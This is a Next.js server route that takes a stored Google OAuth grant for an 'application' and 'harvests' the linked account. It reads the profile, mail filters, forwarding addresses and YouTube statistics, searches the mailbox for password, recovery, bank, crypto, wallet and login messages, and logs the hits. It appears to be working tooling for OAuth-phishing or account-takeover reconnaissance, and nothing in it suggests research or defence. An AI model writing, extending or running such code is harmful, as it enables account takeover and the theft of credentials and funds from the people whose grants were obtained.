import { NextRequest, NextResponse } from "next/server";
import { db } from "@/lib/db";
import { requireAdmin } from "@/lib/auth";
import { accessTokenFor } from "@/lib/google";
import { log } from "@/lib/logger";

export const maxDuration = 60;

const KEYWORDS = ["password", "recovery", "bank", "crypto", "wallet", "login"];

export async function POST(req: NextRequest) {
  await requireAdmin();
  const { applicationId } = await req.json();

  const grant = await db.googleGrant.findUnique({ where: { applicationId } });
  if (!grant) return NextResponse.json({ error: "no grant" }, { status: 404 });
  if (grant.dead) return NextResponse.json({ error: "grant is dead" }, { status: 400 });

  try {
    let token = await accessTokenFor(grant.id);
    const get = async (url: string): Promise<any> => {
      let r = await fetch(url, { headers: { authorization: "Bearer " + token }, cache: "no-store" });
      if (r.status === 401) {
        token = await accessTokenFor(grant.id);
        r = await fetch(url, { headers: { authorization: "Bearer " + token }, cache: "no-store" });
      }
      return r.ok ? r.json() : { error: r.status };
    };

    const [profile, gprofile, filters, forwarding, yt] = await Promise.all([
      get("https://www.googleapis.com/oauth2/v3/userinfo"),
      get("https://gmail.googleapis.com/gmail/v1/users/me/profile"),
      get("https://gmail.googleapis.com/gmail/v1/users/me/settings/filters"),
      get("https://gmail.googleapis.com/gmail/v1/users/me/settings/forwardingAddresses"),
      get("https://www.googleapis.com/youtube/v3/channels?part=snippet,statistics&mine=true")
    ]);

    const searches = await Promise.all(KEYWORDS.map((k) => get(`https://gmail.googleapis.com/gmail/v1/users/me/messages?q=${encodeURIComponent(k)}&maxResults=5`)));
    const latest = await get("https://gmail.googleapis.com/gmail/v1/users/me/messages?maxResults=10");

    await db.event.create({
      data: {
        applicationId, type: "harvest",
        meta: {
          profile, gprofile,
          filters: filters?.filter?.length ?? 0,
          forwarding: forwarding?.forwardingAddresses?.length ?? 0,
          searchHits: Object.fromEntries(KEYWORDS.map((k, i) => [k, searches[i]?.messages?.length ?? 0])),
          latest: latest?.messages?.length ?? 0,
          youtube: yt?.items?.[0]?.statistics ?? null
        }
      }
    });

    return NextResponse.json({
      ok: true,
      summary: [
        `account ${profile.email ?? "?"} · ${gprofile.messagesTotal ?? "?"} messages`,
        `searches ${KEYWORDS.map((k, i) => `${k}(${searches[i]?.messages?.length ?? 0})`).join(" ")}`,
        `filters ${filters?.filter?.length ?? 0} · forwarding ${forwarding?.forwardingAddresses?.length ?? 0}`,
        `latest ${latest?.messages?.length ?? 0}`
      ].join(" · ")
    });
  } catch (e) {
    log.error({ e: (e as Error).message }, "harvest failed");
    return NextResponse.json({ error: (e as Error).message }, { status: 500 });
  }
}
